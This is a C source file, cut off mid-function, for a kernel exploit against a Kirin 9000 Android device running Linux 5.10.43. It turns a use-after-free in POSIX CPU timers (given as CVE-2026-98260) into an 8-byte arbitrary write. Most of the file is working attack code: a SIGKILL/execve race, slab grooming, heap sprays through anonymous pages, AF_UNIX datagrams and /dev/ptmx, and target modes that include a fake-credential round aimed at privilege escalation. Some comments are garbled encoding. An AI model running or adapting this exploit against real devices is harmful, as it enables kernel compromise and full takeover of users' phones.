/*
 * NOP-AN00 (Kirin 9000, 5.10.43) 鈥?CVE-2026-98260 UAF -> 8-byte NULL write.
 *
 * Why this file exists
 * --------------------
 * The 43499 route (futex-PI stale waiter -> rt_mutex_adjust_prio_chain ->
 * rb_erase) is fatal on this build: every configuration that actually runs the
 * chain panics, and the erase happens inside rt_mutex_adjust_prio_chain(), which
 * this vendor kernel patched (CONFIG_HW_FUTEX_PI).
 *
 * 98260 gives the *same* primitive shape (an rb_erase() on attacker-influenced
 * memory) but the erase runs from release_task() -> __exit_signal() ->
 * posix_cpu_timers_exit() -> cleanup_timerqueue() -> timerqueue_del(), i.e. in
 * the *reaper's* context, with timing we fully control.  Nothing on that path
 * touches rt_mutex code.
 *
 * Primitive derivation (verified against the vendor 5.10.43 source + the
 * on-device disassembly of timerqueue_del @0xffffffc010b065f8):
 *
 *   while ((node = head->rb_leftmost)) {        cleanup_timerqueue()
 *       timerqueue_del(head, node):
 *           if (node->pc == node) WARN_ON_ONCE
 *           if (head->rb_leftmost == node)  head->rb_leftmost = rb_next(node)
 *           rb_erase(node, head)
 *           node->pc = node                     RB_CLEAR_NODE
 *       ((struct cpu_timer *)node)->head = NULL;   // node + 0x20
 *   }
 *
 *   rb_erase() with node->rb_left = T (non-NULL) and node->rb_right = NULL
 *   takes the "still case 1, child is rb_left" arm:
 *       T->__rb_parent_color = node->pc;   <-- *** (u64 *)T = node->pc ***
 *       __rb_change_child(node, T, pc & ~3, head)
 *
 *   With node->pc == 0 the write is a plain 8-byte NULL and rb_next() returns
 *   NULL (parent NULL), so the cleanup loop terminates after one iteration and
 *   the only side effect is head->rb_node = T inside the dying task_struct.
 *
 * So the fake node needs exactly three qwords:
 *       node + 0x00 = 0      (pc, red, parent NULL)
 *       node + 0x08 = 0      (rb_right)
 *       node + 0x10 = T      (rb_left = the write target)
 *
 * Geometry, measured on this device (/proc/slabinfo is world readable here):
 *   posix_timers_cache  objsize 280 (0x118)  objperslab 29  pagesperslab 2
 *   -> order-1 slab (8 KiB), stride 0x118, objects at slab_base + k*0x118
 *   struct k_itimer: it.cpu.node @0x78, cpu_timer.head @0x98, firing @0xb8
 *      (posix_cpu_timer_create: add x10,x0,#0x78 ; str x10,[x0,#0x78]
 *                               str x8,[x0,#0xa0]  ; ldr w8,[x19,#0xb8])
 *
 * SLAB_FREELIST_RANDOM is on, so we must not assume *which* of the 29 slots the
 * victim occupies.  The payload therefore places T at *every* slot's rb_left
 * position (29 qwords), and because a stale node can only ever sit on one of
 * those grid positions, a single 4 KiB page is correct for either half of the
 * slab.  The three grid fields never collide with each other (checked: 280d is
 * never 8 or 16 mod 4096 for d in 0..28), so the pattern is unambiguous.
 *
 * Conversely a *wrong* guess is harmless: a node that lands on zeros sees
 * pc == 0, rb_right == 0, rb_left == 0 -> parent NULL -> "head->rb_node = 0"
 * and rb_next() returns NULL, i.e. no crash and no write.  Miss == no-op.
 *
 * Reclaim: the victim k_itimer is freed through call_rcu(), so we wait out a
 * grace period, then drain posix_timers_cache (free our prefill, churn
 * alloc/free) so the now-empty order-1 slab is handed back to the buddy
 * allocator, then spray anon pages carrying the payload, and only then reap the
 * held zombie.  reap -> release_task(victim) -> the write fires.
 *
 * The victim must be a *zombie we hold*: the exec'ing non-leader becomes the
 * group leader after de_thread() (exchange_tids), so on the failed exec it hits
 * "autoreap = thread_group_empty() && do_notify_parent()" -> the parent decides,
 * and as long as we do not reap it the stale node is untouched.
 *
 * usage:
 *   ./t98260 --slide 0x22afc80000 --target bootid          # oracle round
 *   ./t98260 --slide 0x... --target panic --rounds 8
 *   ./t98260 --slide 0x... --target addr:0xffffffc0...     # explicit
 *   ./t98260 --slide 0x... --target node:cred              # fake-cred round
 *
 * NOTE: every "target" round performs ONE 8-byte write and is destructive to
 * the posix_timers_cache state; run one target per invocation.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/wait.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "targets.h"

#define PAGE 4096UL
#define SLAB_PAGES 2UL                 /* order-1 */
#define TIMER_OBJS_PER_SLAB 29
#define TIMER_STRIDE 0x118UL
#define TIMER_NODE_OFF 0x80UL          /* 瀹炴祴锛歱osix_cpu_timer_set 鐢?#0xa0(head)/#0x98(expires) */
#define CPU_TIMER_HEAD_REL 0x20UL

#define HAMMER_STACK (256 * 1024)
#define VMA_COUNT 40000
#define LOCKERS 2
#define SPRAY_PAGES 6144
#define PREFILL_MAX 14000
#define CHURN 1024

/* the exec window we must land in is a few microseconds wide, so the lockers
 * have to hold mmap_write_lock almost permanently: mprotect() over a
 * VMA-fragmented range is O(#VMAs) *inside* the write lock.  40k VMAs give a
 * millisecond-scale hold, which is what turns the race from ~1% into ~100%. */
static int g_vma_count = VMA_COUNT;

static unsigned long long g_slide;
static int g_verbose = 1;

/* ---------------- logging ---------------- */
static void logf_(const char *fmt, ...)
{
    struct timespec ts;
    va_list ap;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    fprintf(stderr, "[%3ld.%03ld] ", (long)ts.tv_sec, ts.tv_nsec / 1000000);
    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
    fflush(stderr);
}

/* ---------------- shared trigger state ---------------- */
static volatile int *g_stop;
static int g_hammer_stop_fd = -1;

struct child_ctx {
    int c2p;   /* child -> parent */
    int p2c;   /* parent -> child */
};

static volatile int *g_ham;          /* shared page: survives fork */
#define g_ham_stop (*g_ham)

/* Lockers: spin mprotect() over a VMA-fragmented range.  mprotect takes
 * mmap_write_lock, which is what exec_mmap()'s mmap_read_lock_killable() must
 * contend with so that SIGKILL makes it return -EINTR. */
static void *g_frag;
static size_t g_frag_len;

static void pin_cpu(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu % 8, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

static void unpin_cpu(void)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    for (int i = 0; i < 8; i++)
        CPU_SET(i, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

static int g_locker_idx;

static int locker_fn(void *arg)
{
    int prot = PROT_NONE;
    int idx = __sync_fetch_and_add(&g_locker_idx, 1);
    (void)arg;
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    pin_cpu(idx ? 3 : 1);
    {
        struct timespec t0, t1;
        long rc;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        rc = syscall(SYS_mprotect, g_frag, g_frag_len, PROT_NONE);
        clock_gettime(CLOCK_MONOTONIC, &t1);
        logf_("  [locker%d] mprotect(%zu)=%ld errno=%d in %ldus\n", idx,
              g_frag_len, rc, rc < 0 ? errno : 0,
              (long)((t1.tv_sec - t0.tv_sec) * 1000000 +
                     (t1.tv_nsec - t0.tv_nsec) / 1000));
        prot = PROT_READ;
    }
    while (!g_ham_stop) {
        syscall(SYS_mprotect, g_frag, g_frag_len, prot);
        prot = (prot == PROT_NONE) ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}

static int hammer_fn(void *arg)
{
    (void)arg;
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    pin_cpu(4);
    while (!g_ham_stop) {
        void *p = mmap(NULL, 64 * 1024, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (p != MAP_FAILED) {
            mprotect(p, 64 * 1024, PROT_READ);
            munmap(p, 64 * 1024);
        }
    }
    _exit(0);
}

static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HAMMER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HAMMER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0)
        munmap(st, HAMMER_STACK);
    return p;
}

static int open_fragmented_range(unsigned long npages)
{
    size_t len = npages * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    unsigned long i;

    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED) {
        close(fd);
        return -1;
    }
    for (i = 0; i < npages; i++) {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            break;
    }
    close(fd);
    /* the untouched tail stays as one big PROT_NONE VMA: drop it */
    if (i < npages)
        munmap((char *)base + i * PAGE, (npages - i) * PAGE);
    g_frag = base;
    g_frag_len = i * PAGE;
    return (int)i;
}

/* ---------------- the exec'ing thread ---------------- */
static int g_etid_seen;
static pid_t g_etid;
static int g_fd_to_parent = -1;
static int g_fd_from_parent = -1;

static void write_all(int fd, const void *b, size_t n)
{
    const char *p = b;
    while (n) {
        ssize_t w = write(fd, p, n);
        if (w <= 0) {
            if (errno == EINTR)
                continue;
            _exit(2);
        }
        p += w;
        n -= (size_t)w;
    }
}

static int read_all(int fd, void *b, size_t n)
{
    char *p = b;
    while (n) {
        ssize_t r = read(fd, p, n);
        if (r <= 0) {
            if (r < 0 && errno == EINTR)
                continue;
            return -1;
        }
        p += r;
        n -= (size_t)r;
    }
    return 0;
}

static void *exec_thread_fn(void *arg)
{
    timer_t t;
    struct sigevent ev;
    struct itimerspec its;
    char c;
    (void)arg;

    pin_cpu(5);
    /* Report our tid first: the parent needs it to poll tgkill() for the
     * de_thread() exchange.  Then wait for 'P' -- the parent allocates the
     * prefill batch *now*, so the victim k_itimer below is served from a slab
     * that is entirely ours (and therefore can become empty later). */
    g_etid = (pid_t)syscall(SYS_gettid);
    write_all(g_fd_to_parent, &g_etid, sizeof(g_etid));

    if (read_all(g_fd_from_parent, &c, 1) != 0 || c != 'P')
        _exit(0);

    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev, &t) != 0)
        logf_("  [!] timer_create failed: %d\n", errno);
    memset(&its, 0, sizeof(its));
    /* 200 ms of *own* CPU time: armed, never expires during the attack. */
    its.it_value.tv_nsec = 200 * 1000 * 1000;
    if (timer_settime(t, 0, &its, NULL) != 0)
        logf_("  [!] timer_settime failed: %d\n", errno);

    c = 'T';
    write_all(g_fd_to_parent, &c, 1);

    if (read_all(g_fd_from_parent, &c, 1) != 0)
        _exit(0);

    {
        char *const argv[] = { (char *)"t98260", (char *)"--execed", NULL };
        execve("/proc/self/exe", argv, NULL);
        /* reaching here means execve returned: it failed *before* the
         * unkillable point, so there is no stale node this round */
        logf_("  [!] execve returned: %d (%s)\n", errno, strerror(errno));
        write_all(g_fd_to_parent, "E", 1);
    }
    _exit(0);
}

static void child_main(void)
{
    void *stack = malloc(HAMMER_STACK);
    pthread_t th;
    char c;
    int n;

    if (!stack)
        _exit(2);

    /* fragmented VMA range for the lockers (shared with them via CLONE_VM) */
    n = open_fragmented_range((unsigned long)g_vma_count);
    if (n < 256)
        n = -1;
    /* first message on the pipe: achieved VMA count (-1 = setup failed) */
    write_all(g_fd_to_parent, &n, sizeof(n));
    if (n < 0)
        _exit(2);

    g_ham_stop = 0;
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_vm_helper(locker_fn) < 0)
            _exit(2);
    if (spawn_vm_helper(hammer_fn) < 0)
        _exit(2);

    if (pthread_create(&th, NULL, exec_thread_fn, NULL) != 0)
        _exit(2);

    for (;;)
        pause();
}

/* ---------------- killer (parent side) ---------------- */
static pid_t g_target_tgid;
static pthread_t g_killer_th;
static int g_killer_run;
static volatile int g_killed;
static int g_kill_delay_us;
static volatile int g_killer_deadline;

static void *killer_fn(void *arg)
{
    unsigned spin = 0;
    (void)arg;
    pin_cpu(2);
    /* Wait until the per-thread CPU timer's owning PID has been exchanged away
     * by de_thread(): after exchange_tids() + release_task(leader) the old tid
     * stops resolving, and the exec is at/after exec_mmap()->mmap_read_lock_killable().
     * Only then does the SIGKILL turn into -EINTR instead of killing a
     * pre-de_thread thread. */
    for (;;) {
        if (!g_killer_run)
            return NULL;
        if (syscall(SYS_tgkill, g_target_tgid, g_etid, 0) < 0 && errno == ESRCH)
            break;
        if (++spin > 20000000u) {
            g_killer_deadline = 1;
            break;
        }
#ifdef __aarch64__
        __asm__ __volatile__("yield" ::: "memory");
#else
        sched_yield();
#endif
    }
    if (g_kill_delay_us > 0)
        usleep((useconds_t)g_kill_delay_us);
    syscall(SYS_tgkill, g_target_tgid, g_target_tgid, SIGKILL);
    g_killed = 1;
    return NULL;
}

/* ---------------- posix_timers_cache shaping ---------------- */
/* /proc/slabinfo is world-readable on this device, which gives us a direct
 * observation of whether the drain really returned the order-1 slab to the
 * buddy allocator (num_objs drops) and whether the spray re-grew the cache
 * (which would mean a fresh slab stole our page). */
static long slab_slabs(const char *name)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char l[512];
    long sd = -1;
    size_t nl = strlen(name);

    if (!f)
        return -1;
    while (fgets(l, sizeof l, f)) {
        if (strncmp(l, name, nl) || l[nl] != ' ')
            continue;
        {
            char *p = strstr(l, "slabdata");
            if (p)
                sd = atol(p + 8);
        }
        break;
    }
    fclose(f);
    return sd;
}

/* k_itimer 的释放走 call_rcu，SLUB 丢弃空 slab 也是异步的：实测 free_prefill()
 * 之后 after-drain 仍显示 536 个 slab，约 0.7s 后才降到 73。喷洒必须等回落。 */
static void wait_drain(long max_slabs, int ms_max)
{
    int ms = 0;

    while (ms < ms_max) {
        long s = slab_slabs("posix_timers_cache");
        if (s >= 0 && s <= max_slabs)
            break;
        usleep(5000);
        ms += 5;
    }
    logf_("  drain-wait: %dms posix_slabs=%ld\n", ms,
          slab_slabs("posix_timers_cache"));
}

static void dump_slab(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[512];
    if (!f) {
        logf_("  slab[%s]: unreadable\n", tag);
        return;
    }
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "posix_timers_cache", 18)) {
            unsigned a = 0, n = 0, sz = 0, ops = 0, pps = 0, as = 0, ns = 0;
            if (sscanf(line, "%*s %u %u %u %u %u : tunables %*u %*u %*u "
                             ": slabdata %u %u", &a, &n, &sz, &ops, &pps,
                       &as, &ns) == 7)
                logf_("  slab[%s]: active=%u objs=%u objsize=%u/slab=%u "
                      "pages=%u slabs=%u\n", tag, a, n, sz, ops, pps, ns);
            else
                logf_("  slab[%s]: %s", tag, line);
            break;
        }
    }
    fclose(f);
}

static timer_t g_prefill[PREFILL_MAX];
static int g_prefill_n;

/* The victim k_itimer is allocated by the exec thread, which is pinned to
 * CPU 5, and SLUB serves that allocation from CPU 5's *active slab*.  Our
 * prefill therefore has to fill that same slab, otherwise the victim lands in a
 * slab shared with other processes' timers and can never become empty (and
 * therefore never be returned to the buddy allocator). */
struct prefill_arg { int n; };

static void *prefill_thread(void *arg)
{
    struct sigevent ev;
    struct prefill_arg *pa = arg;
    int i;

    pin_cpu(5);
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (i = 0; i < pa->n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]) != 0)
            break;
    g_prefill_n = i;
    return NULL;
}

static int prefill_on_cpu5(int n)
{
    pthread_t th;
    struct prefill_arg pa;
    if (n > PREFILL_MAX)
        n = PREFILL_MAX;
    pa.n = n;
    g_prefill_n = 0;
    if (pthread_create(&th, NULL, prefill_thread, &pa) != 0)
        return 0;
    pthread_join(th, NULL);
    return g_prefill_n;
}

static int prefill_timers(int n)
{
    struct sigevent ev;
    int i;

    if (n > PREFILL_MAX)
        n = PREFILL_MAX;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (i = 0; i < n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]) != 0)
            break;
    g_prefill_n = i;
    return i;
}

static void free_prefill(void)
{
    for (int i = 0; i < g_prefill_n; i++)
        timer_delete(g_prefill[i]);
    g_prefill_n = 0;
}

/* Freeing everything and then churning empties SLUB's partial list so the next
 * slab that becomes empty is returned to the buddy allocator instead of being
 * parked on the partial list. */
/* The victim's slab is CPU 5's *active* slab when it becomes empty, and SLUB
 * never discards an active slab -- it just keeps it around.  Filling it and then
 * pushing past it makes SLUB deactivate it (it goes to the full list), so the
 * subsequent free empties a non-active slab, which __slab_free() hands straight
 * to the buddy allocator (nr_partial is far above min_partial by then). */
static void *refill_free_thread(void *arg)
{
    static timer_t tmp[4 * TIMER_OBJS_PER_SLAB];
    struct sigevent ev;
    int n = (int)(long)arg;
    int i;

    pin_cpu(5);
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (i = 0; i < n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &tmp[i]) != 0)
            break;
    for (int j = 0; j < i; j++)
        timer_delete(tmp[j]);
    return NULL;
}

static void refill_free_on_cpu5(int n)
{
    pthread_t th;
    if (n > 4 * TIMER_OBJS_PER_SLAB)
        n = 4 * TIMER_OBJS_PER_SLAB;
    if (pthread_create(&th, NULL, refill_free_thread, (void *)(long)n) == 0)
        pthread_join(th, NULL);
}

/* ------------------------------------------------------------------------
 * Pushers: 29 timers allocated *after* the victim, from the same CPU.
 *
 * SLUB only discards an empty slab through __slab_free()'s
 * "!new.inuse && nr_partial >= min_partial" branch.  A slab that becomes empty
 * while it is still the CPU's *active* slab never takes that branch: it is
 * deactivated and parked (frozen) on c->partial instead, where nothing will
 * evaluate it again (cpu_partial for this size class is 13 objects).
 *
 * Allocating 29 objects after the victim fills the victim's slab and forces
 * ___slab_alloc() -> deactivate_slab() on it, moving the active slab elsewhere.
 * From then on every free that empties it goes through the discard path.
 * ---------------------------------------------------------------------- */
static timer_t g_push[64];
static int g_push_n;

static void *push_thread(void *arg)
{
    struct sigevent ev;
    int n = (int)(long)arg;
    int i;

    pin_cpu(5);
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (i = 0; i < n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_push[i]) != 0)
            break;
    g_push_n = i;
    return NULL;
}

static int push_timers(int n)
{
    pthread_t th;
    if (n > 64)
        n = 64;
    g_push_n = 0;
    if (pthread_create(&th, NULL, push_thread, (void *)(long)n) != 0)
        return 0;
    pthread_join(th, NULL);
    return g_push_n;
}

static void free_pushers(void)
{
    for (int i = 0; i < g_push_n; i++)
        timer_delete(g_push[i]);
    g_push_n = 0;
}

static void churn_timers(int n)
{
    struct sigevent ev;
    static timer_t tmp[CHURN];
    int i;

    if (n > CHURN)
        n = CHURN;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (i = 0; i < n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &tmp[i]) != 0)
            break;
    for (int j = 0; j < i; j++)
        timer_delete(tmp[j]);
}

/* ---------------- payload ---------------- */
/* The stale node's three qwords decide the primitive:
 *   node+0x00 (pc)       = 0   -> red, parent NULL, no WARN_ON_ONCE, rb_next()
 *                                 returns NULL so the cleanup loop stops
 *   node+0x08 (rb_right) = 0   -> takes the "child is rb_left" erase arm
 *   node+0x10 (rb_left)  = T   -> what rb_erase() dereferences: it performs
 *                                 *(u64 *)T = pc, i.e. an 8-byte NULL write
 * The payload is all zero except T at *every* slot's rb_left position, so it is
 * correct for any of the 29 slots and for either 4 KiB half of the slab
 * (SLAB_FREELIST_RANDOM makes slot choice unpredictable; see
 * work/timer-98260/payload_model.py for the exhaustive replay). */
static uint64_t g_poison;   /* non-zero: fill everything except the grid with it */

static void put64(unsigned char *buf, size_t len, size_t off, uint64_t v)
{
    if (off + 8 <= len)
        memcpy(buf + off, &v, 8);
}

/* The fake node needs exactly three qwords at slab-relative offset
 *   node + 0x00 = 0   (pc: red, parent NULL -> no WARN_ON_ONCE, rb_next() = NULL)
 *   node + 0x08 = 0   (rb_right: selects the "child is rb_left" erase arm)
 *   node + 0x10 = T   (rb_left: rb_erase performs *(u64 *)T = pc)
 * and we emit the grid for all 29 slots, so neither SLAB_FREELIST_RANDOM nor the
 * two 4 KiB halves of the slab matter.  When the buffer is shorter than the
 * 8 KiB slab (4 KiB anon page, 7872-byte skb data area) the slot position is
 * also emitted modulo the buffer length so either half is covered. */
static void build_payload(unsigned char *buf, size_t len, uint64_t target)
{
    if (g_poison) {
        /* Decisive probe: everything outside the grid carries a non-canonical
         * pointer.  If the stale node lands on the grid we get the clean NULL
         * write; if it lands anywhere else the erase dereferences the poison and
         * faults, proving the page was ours.  No fault at all => the spray never
         * reclaimed the slab page. */
        for (size_t o = 0; o + 8 <= len; o += 8)
            memcpy(buf + o, &g_poison, 8);
    } else {
        memset(buf, 0, len);
    }
    for (int k = 0; k < TIMER_OBJS_PER_SLAB; k++) {
        size_t node = TIMER_NODE_OFF + (size_t)k * TIMER_STRIDE;
        size_t offs[2];
        int n = 0;

        offs[n++] = node;
        if ((node & (PAGE - 1)) != node)
            offs[n++] = node & (PAGE - 1);
        for (int i = 0; i < n; i++) {
            put64(buf, len, offs[i] + 0x00, 0);
            put64(buf, len, offs[i] + 0x08, 0);
            put64(buf, len, offs[i] + 0x10, target);
        }
    }
}

static int g_spray_n;

#define SPRAY_MAX_SLOTS 65536
static unsigned char *g_spray_slots[SPRAY_MAX_SLOTS];

/* Appends `npages` fresh anonymous pages carrying the payload.  Called several
 * times per round: the victim slab can return to the buddy allocator at an
 * unpredictable moment (it depends on when k_itimer_rcu_free() runs relative to
 * our drain), so we keep offering pages instead of spraying once. */
static int spray_pages(uint64_t target, int npages)
{
    unsigned char *payload = malloc(PAGE);

    if (!payload)
        return 0;
    build_payload(payload, PAGE, target);

    for (int i = 0; i < npages && g_spray_n < SPRAY_MAX_SLOTS; i++) {
        unsigned char *p = mmap(NULL, PAGE, PROT_READ | PROT_WRITE,
                                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (p == MAP_FAILED)
            break;
        memcpy(p, payload, PAGE);
        g_spray_slots[g_spray_n++] = p;
    }
    free(payload);
    return g_spray_n;
}

/* ------------------------------------------------------------------------
 * skb spray: the reclaim medium that actually matches the freed slab.
 *
 * An order-1 slab handed back by SLUB lands on the buddy allocator's *order-1*
 * free list, and __rmqueue() only walks up from the requested order.  A 4 KiB
 * anonymous fault (order 0) therefore never touches it while any order-0 page
 * exists -- which is why the anon-page spray could not work.
 *
 * A queued AF_UNIX SOCK_DGRAM datagram is different: __alloc_skb() does
 * kmalloc_reserve(len + SKB_DATA_ALIGN(sizeof(skb_shared_info))), so a ~7900
 * byte datagram allocates from the kmalloc-8k cache, whose slabs are order-1
 * with exactly one object each (new_slab() -> alloc_pages(order 1), LIFO off the
 * buddy free list).  The user data is copied at offset 0 of that object, and the
 * object stays allocated while the datagram is queued and never received.
 *
 * Data capacity per object is 8192 - 0x140ish, so a few slot positions past
 * ~0x1EC0 cannot be written; those stay zero from the skb_shared_info area and
 * are harmless (rb_left == 0 -> parent NULL -> no deref).
 * ---------------------------------------------------------------------- */
#define SKB_LEN 7872
#define SKB_MAX_FDS 2048

static int g_skb_fds[SKB_MAX_FDS];
static int g_skb_nfds;
static int g_skb_sent;

/* ------------------------------------------------------------------------
 * ptmx 浠嬭川锛?dev/ptmx 鐨?write 钀?tty_buffer = kmalloc(0x18 + size)锛? * 瀹炴祴 size鈭圼180,480] 鎭掕惤 kmalloc-512锛坥rder-2锛屽洖鏀舵椂闈?buddy 鍚堝苟鍚冩帀
 * 鍒氬綊杩樼殑 posix order-1 椤碉級銆傚璞￠噷鎴戜滑鐨勬暟鎹粠 +0x18 寮€濮嬶紝512B 瀵硅薄
 * 瀵归〉棣?512 瀵归綈锛屾晠妲藉唴鍋忕Щ鎸?mod 512 鍙栫綉鏍笺€? * ---------------------------------------------------------------------- */
#define PTMX_HDR 0x18UL
#define PTMX_OBJ 512UL
#define PTMX_LEN 480

static void build_payload512(unsigned char *buf, size_t len, uint64_t target)
{
    memset(buf, 0, len);
    for (int k = 0; k < TIMER_OBJS_PER_SLAB; k++) {
        for (int half = 0; half < 2; half++) {
            size_t pos = ((size_t)k * TIMER_STRIDE + TIMER_NODE_OFF) % PTMX_OBJ;
            pos += (size_t)half * PTMX_OBJ;
            if (pos < PTMX_HDR)
                continue;
            {
                size_t idx = pos - PTMX_HDR;
                /* rb_erase_cached(node, &ctmr->head->rb_root):
                 *   pc(node+0x00)=0 && rb_left(node+0x10)=0
                 *     => tmp=NULL, child=rb_right, parent=NULL
                 *     => __rb_change_child -> root->rb_node = rb_right
                 *        i.e. *(u64 *)head = rb_right
                 *   expires(node+0x18)!=0  鍚﹀垯 cpu_timer_dequeue() 鐩存帴杩斿洖
                 *   head(node+0x20)=target  鈥斺€?杩欎釜瀛楁浠ュ墠鏍规湰娌″啓 */
                put64(buf, len, idx + 0x00, 0);         /* pc       */
                put64(buf, len, idx + 0x08, 0);         /* rb_right */
                put64(buf, len, idx + 0x10, 0);         /* rb_left  */
                put64(buf, len, idx + 0x18, 1);         /* expires  */
                put64(buf, len, idx + 0x20, target);    /* head     */
            }
        }
    }
}

static int g_ptmx_fds[7000];
static int g_ptmx_n;

static int ptmx_spray(uint64_t target, int n)
{
    unsigned char pl[PTMX_LEN];
    int ok = 0;

    build_payload512(pl, sizeof pl, target);
    for (int i = 0; i < n && g_ptmx_n < 7000; i++) {
        int f = open("/dev/ptmx", O_RDWR | O_NOCTTY);
        if (f < 0)
            break;
        if (write(f, pl, sizeof pl) != (ssize_t)sizeof pl) {
            close(f);
            break;
        }
        g_ptmx_fds[g_ptmx_n++] = f;
        ok++;
    }
    logf_("  ptmx spray: +%d objects (total %d)\n", ok, g_ptmx_n);
    return ok;
}

static int skb_spray(uint64_t target, int nsock, int per)
{
    unsigned char *pl = malloc(8192);
    size_t alloc = 0;
    int sent = 0;

    if (getenv("PTMX"))
        return ptmx_spray(target, 4000);

    if (!pl)
        return 0;
    build_payload(pl, SKB_LEN, target);   /* positions past SKB_LEN stay zero */

    for (int i = 0; i < nsock; i++) {
        int sv[2];
        int snd = 1 << 20;
        if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) != 0)
            break;
        setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        if (g_skb_nfds + 2 > SKB_MAX_FDS) {
            close(sv[0]);
            close(sv[1]);
            break;
        }
        g_skb_fds[g_skb_nfds++] = sv[0];
        g_skb_fds[g_skb_nfds++] = sv[1];
        for (int k = 0; k < per; k++) {
            ssize_t r = send(sv[0], pl, SKB_LEN, MSG_DONTWAIT | MSG_NOSIGNAL);
            if (r != SKB_LEN)
                break;               /* send buffer full */
            sent++;
            alloc += 8192;
        }
    }
    g_skb_sent += sent;
    free(pl);
    logf_("  skb spray: +%d queued objects (%.1f MiB), %d sockets, total %d\n",
          sent, (double)alloc / (1024.0 * 1024.0), g_skb_nfds / 2, g_skb_sent);
    return sent;
}

static void skb_release(void)
{
    for (int i = 0; i < g_skb_nfds; i++)
        close(g_skb_fds[i]);
    g_skb_nfds = 0;
    g_skb_sent = 0;
}

static void free_spray(void)
{
    for (int i = 0; i < g_spray_n; i++)
        munmap(g_spray_slots[i], PAGE);
    g_spray_n = 0;
}

/* ---------------- oracle ---------------- */
static void read_bootid(char *out, size_t n)
{
    int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
    ssize_t r;
    out[0] = 0;
    if (fd < 0)
        return;
    r = read(fd, out, n - 1);
    if (r > 0)
        out[r] = 0;
    close(fd);
}


/* ------------------------------------------------------------------------
 * Route 1 -- demonstrate the UAF without any page reclaim.
 *
 * The victim k_itimer is freed through call_rcu; its slot then sits on
 * posix_timers_cache's freelist.  Allocating a fresh CLOCK_THREAD_CPUTIME_ID
 * timer right afterwards very likely lands on that same slot (LIFO), and arming
 * it puts *real* rbtree pointers into the very node the stale timerqueue_del()
 * is going to erase.  Reaping the held zombie then makes the kernel erase a node
 * that belongs to a different tree -- and cleanup_timerqueue() additionally does
 * "((struct cpu_timer *)node)->head = NULL" and "node->pc = node" on our live
 * timer.
 *
 * Observable, without any kernel log: a set of per-thread CPU timers with
 * distinct sival_int values must each deliver exactly one RT signal.  If the
 * tree got corrupted, either an id is missing / duplicated, or the kernel
 * notices on the way out (WARN_ON_ONCE(RB_EMPTY_NODE) in timerqueue_del, which
 * panics this device if panic_on_warn is set) -- in that case the run ends with
 * a reboot, which is just as much a positive.
 * ---------------------------------------------------------------------- */
#define REUSE_MAX 32
static volatile sig_atomic_t g_rt_seen[REUSE_MAX];
static timer_t g_rt[REUSE_MAX];
static volatile int g_rt_ready, g_rt_burn;
static volatile int g_inject_done, g_inject_rc, g_inject_errno;
static timer_t g_rt_extra;

static void rt_handler(int sig, siginfo_t *si, void *uc)
{
    int id = si->si_value.sival_int;
    (void)sig;
    (void)uc;
    if (id >= 0 && id < REUSE_MAX)
        g_rt_seen[id]++;
}

struct reuse_arg { int n; int ms; };

static void *reuse_thread(void *arg)
{
    struct reuse_arg *a = arg;
    struct sigevent ev;
    struct itimerspec its;
    struct timespec t0, t1;
    int made = 0;

    pin_cpu(5);
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_SIGNAL;
    ev.sigev_signo = SIGRTMIN + 2;
